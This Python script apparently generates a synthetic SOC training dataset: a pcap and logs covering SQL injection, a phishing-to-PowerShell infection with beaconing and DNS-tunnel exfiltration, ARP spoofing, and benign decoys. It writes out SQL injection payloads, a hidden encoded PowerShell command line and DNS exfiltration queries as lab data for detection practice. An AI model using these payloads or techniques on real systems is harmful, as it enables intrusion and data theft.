#!/usr/bin/env python3
"""Generate one synthetic SOC shift (2026-12-21 13:00-14:00 UTC) for lab 02-11.

Several things happen in the same hour - some malicious, some approved, some just noisy:
  A  external recon + SQL injection against the shop (198.51.100.44)
  B  AI-written spear-phish -> encoded PowerShell -> HTTPS beacon -> DNS-tunnel exfiltration (PC-HR03, user dana)
  C  ARP spoofing of the gateway on the user VLAN by an unmanaged device (MAC 02:00:00:00:01:99)
  D  an APPROVED load test that looks like a SYN flood (change CHG-4471, from 10.20.99.70)
  E  noisy-but-benign: a vulnerability scanner (10.20.99.71, approved weekly scan) and a backup job's large upload

Output directory receives: shift.pcap, email.log, proxy.log, ngfw.csv, sysmon.jsonl, flows.csv, change-calendar.csv,
asset-inventory.csv. All addresses are RFC 1918 / RFC 5737, all names .example; nothing is sent on a network.
Usage: python3 gen_shift.py OUTDIR      (requires scapy)
"""
from __future__ import annotations

import base64
import csv
import json
import random
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

from scapy.all import ARP, DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap

T0 = datetime(2026, 12, 21, 13, 0, 0, tzinfo=timezone.utc)
rnd = random.Random(2112)  # noqa: S311 - deterministic synthetic data, not cryptography
SHOP, RES, GW = "10.20.100.20", "10.20.100.53", "10.20.10.1"
HR03, LOADGEN, VSCAN, BACKUP = "10.20.10.83", "10.20.99.70", "10.20.99.71", "10.20.100.60"
ATK, C2 = "198.51.100.44", "203.0.113.177"
pk: list = []


def at(sec: float, p, src_mac: str = "02:00:00:00:00:10", dst_mac: str = "02:00:00:00:00:01") -> None:
    p = Ether(src=src_mac, dst=dst_mac) / p
    p.time = T0.timestamp() + sec
    pk.append(p)


def tcp_req(sec: float, src: str, dst: str, dport: int, payload: bytes, sport: int) -> None:
    at(sec, IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="S", seq=1))
    at(sec + 0.001, IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="SA", seq=7, ack=2))
    at(sec + 0.002, IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=2, ack=8))
    at(sec + 0.003, IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="PA", seq=2, ack=8) / Raw(payload))
    rsp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"
    at(sec + 0.004, IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="PA", seq=8, ack=2 + len(payload)) / Raw(rsp))
    at(sec + 0.005, IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="FA", seq=2 + len(payload), ack=8 + len(rsp)))
    at(sec + 0.006, IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="FA", seq=8 + len(rsp), ack=3 + len(payload)))


def hello(sni: str) -> bytes:
    h = sni.encode()
    ext = b"\x00\x00" + (len(h) + 5).to_bytes(2, "big") + (len(h) + 3).to_bytes(2, "big") + b"\x00" + len(h).to_bytes(2, "big") + h
    body = b"\x03\x03" + bytes(32) + b"\x00\x00\x02\x13\x01\x01\x00" + len(ext).to_bytes(2, "big") + ext
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + len(hs).to_bytes(2, "big") + hs


def build_pcap(out: Path) -> None:
    # E: approved weekly vulnerability scan of the server VLAN (noisy, benign)
    for i, port in enumerate([21, 22, 25, 80, 443, 445, 3306, 3389, 8080]):
        for h in (SHOP, RES, BACKUP):
            at(60 + i * 0.05, IP(src=VSCAN, dst=h) / TCP(sport=45000 + i, dport=port, flags="S"))
    # A: external recon then SQL injection
    for i, port in enumerate(range(1, 1025, 8)):
        at(300 + i * 0.01, IP(src=ATK, dst=SHOP) / TCP(sport=60000, dport=port, flags="S"))
    for n, q in enumerate(["1%27%20OR%20%271%27%3D%271", "1%27%20UNION%20SELECT%20name,card_no%20FROM%20customers--%20-",
                           "1%27%20AND%20SLEEP(5)--%20-"]):
        tcp_req(420 + n * 20, ATK, SHOP, 80, f"GET /products?id={q} HTTP/1.1\r\nHost: shop.corp.example.com\r\n"
                                          f"User-Agent: Mozilla/5.0 (compatible)\r\n\r\n".encode(), 51000 + n)
    # B: dropper download, beacon, DNS tunnel
    tcp_req(900, HR03, "203.0.113.176", 80, b"GET /hr/benefits-2027.docm HTTP/1.1\r\nHost: hr-benefits-portal.example\r\n\r\n", 52000)
    for n in range(10):
        at(960 + n * 120 + rnd.uniform(-3, 3), IP(src=HR03, dst=C2) / TCP(sport=52100 + n, dport=443, flags="PA") / Raw(hello("telemetry-sync.example")))
    data = b"LAB HR EXPORT employee_id,salary_band,manager;" * 30
    for n, i in enumerate(range(0, len(data), 30)):
        label = base64.b32encode(data[i:i + 30]).decode().rstrip("=").lower()
        q = f"{label}.{n:03d}.d.telemetry-sync.example"
        at(2400 + n * 0.8, IP(src=HR03, dst=RES) / UDP(sport=33000 + n, dport=53) / DNS(id=n, rd=1, qd=DNSQR(qname=q, qtype="TXT")))
        at(2400 + n * 0.8 + 0.01, IP(src=RES, dst=HR03) / UDP(sport=53, dport=33000 + n) /
           DNS(id=n, qr=1, ra=1, rd=1, qd=DNSQR(qname=q, qtype="TXT"), an=DNSRR(rrname=q, type="TXT", rdata=["ok"])))
    # C: ARP spoofing of the gateway by an unmanaged device
    for n in range(6):
        p = ARP(op=2, hwsrc="02:00:00:00:01:99", psrc=GW, hwdst="ff:ff:ff:ff:ff:ff", pdst="10.20.10.255")
        at(1500 + n * 10, p, src_mac="02:00:00:00:01:99", dst_mac="ff:ff:ff:ff:ff:ff")
    at(1499, ARP(op=2, hwsrc="02:00:00:00:00:01", psrc=GW, hwdst="ff:ff:ff:ff:ff:ff", pdst="10.20.10.255"),
       src_mac="02:00:00:00:00:01", dst_mac="ff:ff:ff:ff:ff:ff")
    # D: approved load test (looks like a SYN flood)
    for n in range(600):
        at(3000 + n * 0.004, IP(src=LOADGEN, dst=SHOP) / TCP(sport=rnd.randint(1024, 65535), dport=80, flags="S"))
    # normal DNS
    for n in range(40):
        name = rnd.choice(["www.example.com", "intranet.corp.example.com", "docs.example.net"])
        cli = f"10.20.10.{rnd.randint(20, 90)}"
        at(n * 80, IP(src=cli, dst=RES) / UDP(sport=40000 + n, dport=53) / DNS(id=5000 + n, rd=1, qd=DNSQR(qname=name)))
    pk.sort(key=lambda p: p.time)
    wrpcap(str(out / "shift.pcap"), pk)


def ts(sec: float) -> str:
    return (T0 + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%SZ")


def build_logs(out: Path) -> None:
    (out / "email.log").write_text(
        f'{ts(780)} mid=88120 from=<benefits@hr-benefits-portal.example> to=<dana@corp.example.com> subject="Your 2027 benefits '
        'selection closes today" spf=pass dkim=pass dmarc=pass attachment="" url_count=1 '
        'urls="http://hr-benefits-portal.example/hr/benefits-2027.docm" url_category=newly-registered spam_score=3.1 action=deliver '
        'note="fluent personalised text referencing dana\'s real manager and team (likely AI-assisted)"\n'
        f'{ts(800)} mid=88121 from=<it-notice@corp.example.com> to=<all@corp.example.com> subject="Weekly vulnerability scan '
        'tonight" spf=pass dkim=pass dmarc=pass action=deliver\n')
    (out / "proxy.log").write_text(
        f"{ts(900)} {HR03} dana GET http://hr-benefits-portal.example/hr/benefits-2027.docm 200 48211 application/vnd.ms-word "
        "category=newly-registered action=allow\n"
        f"{ts(3300)} {BACKUP} svc-backup CONNECT backup.vendor.example:443 200 2147483648 - category=business action=allow\n")
    with open(out / "ngfw.csv", "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["time", "src", "user", "dst", "dport", "app", "risk", "category", "action", "bytes_out"])
        w.writerow([ts(960), HR03, "CORP\\dana", C2, 443, "ssl", "high", "uncategorized", "allow", 1800])
        w.writerow([ts(3300), BACKUP, "CORP\\svc-backup", "192.0.2.60", 443, "backup-cloud", "low", "business", "allow", 2147483648])
        w.writerow([ts(420), ATK, "", SHOP, 80, "web-browsing", "medium", "", "allow", 210])
    enc = base64.b64encode("Write-Output 'LAB SIMULATION ONLY'".encode("utf-16-le")).decode()
    ev = [{"UtcTime": ts(915), "EventID": 1, "Computer": "PC-HR03", "User": "CORP\\dana", "ProcessId": 7120,
           "Image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "CommandLine": "WINWORD.EXE benefits-2027.docm",
           "ParentImage": r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", "ParentProcessId": 3020},
          {"UtcTime": ts(931), "EventID": 1, "Computer": "PC-HR03", "User": "CORP\\dana", "ProcessId": 7388,
           "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
           "CommandLine": f"powershell -nop -w hidden -enc {enc}", "ParentImage": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
           "ParentProcessId": 7120},
          {"UtcTime": ts(960), "EventID": 3, "Computer": "PC-HR03", "ProcessId": 7388,
           "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "DestinationIp": C2, "DestinationPort": 443,
           "DestinationHostname": "telemetry-sync.example"},
          {"UtcTime": ts(2390), "EventID": 1, "Computer": "PC-HR03", "User": "CORP\\dana", "ProcessId": 8010,
           "Image": r"C:\Windows\System32\nslookup.exe", "CommandLine": "nslookup -type=TXT <chunk>.d.telemetry-sync.example 10.20.100.53",
           "ParentImage": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "ParentProcessId": 7388}]
    (out / "sysmon.jsonl").write_text("\n".join(json.dumps(e) for e in ev) + "\n")
    with open(out / "flows.csv", "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["start", "src", "dst", "dport", "proto", "packets", "bytes"])
        w.writerow([ts(3000), LOADGEN, SHOP, 80, "TCP", 600, 24000])
        w.writerow([ts(3300), BACKUP, "192.0.2.60", 443, "TCP", 1500000, 2147483648])
        w.writerow([ts(2400), HR03, RES, 53, "UDP", 48, 6900])
    (out / "change-calendar.csv").write_text(
        "change,start_utc,end_utc,owner,description,source_hosts\n"
        "CHG-4471,2026-12-21T13:45:00Z,2026-12-21T14:15:00Z,web-team,Load test of shop front end (SYN-heavy),10.20.99.70\n"
        "CHG-4402,2026-12-21T13:00:00Z,2026-12-21T13:30:00Z,secops,Weekly authenticated vulnerability scan,10.20.99.71\n"
        "CHG-4480,2026-12-21T13:50:00Z,2026-12-21T15:00:00Z,infra,Offsite backup to backup.vendor.example,10.20.100.60\n")
    (out / "asset-inventory.csv").write_text(
        "ip,hostname,owner,criticality,managed\n"
        f"{SHOP},SHOP-WEB01,ecommerce,high,yes\n{HR03},PC-HR03,dana (HR),high (HR data),yes\n{RES},DNS01,infra,high,yes\n"
        f"{BACKUP},BKP01,infra,medium,yes\n{LOADGEN},LOADGEN01,web-team,low,yes\n{VSCAN},VSCAN01,secops,low,yes\n"
        f"{GW},R1 (gateway),infra,high,yes\n")


def main() -> None:
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    out = Path(sys.argv[1])
    out.mkdir(parents=True, exist_ok=True)
    build_pcap(out)
    build_logs(out)
    print(f"shift 2026-12-21 13:00-14:00Z written to {out} ({len(pk)} packets)")


if __name__ == "__main__":
    main()
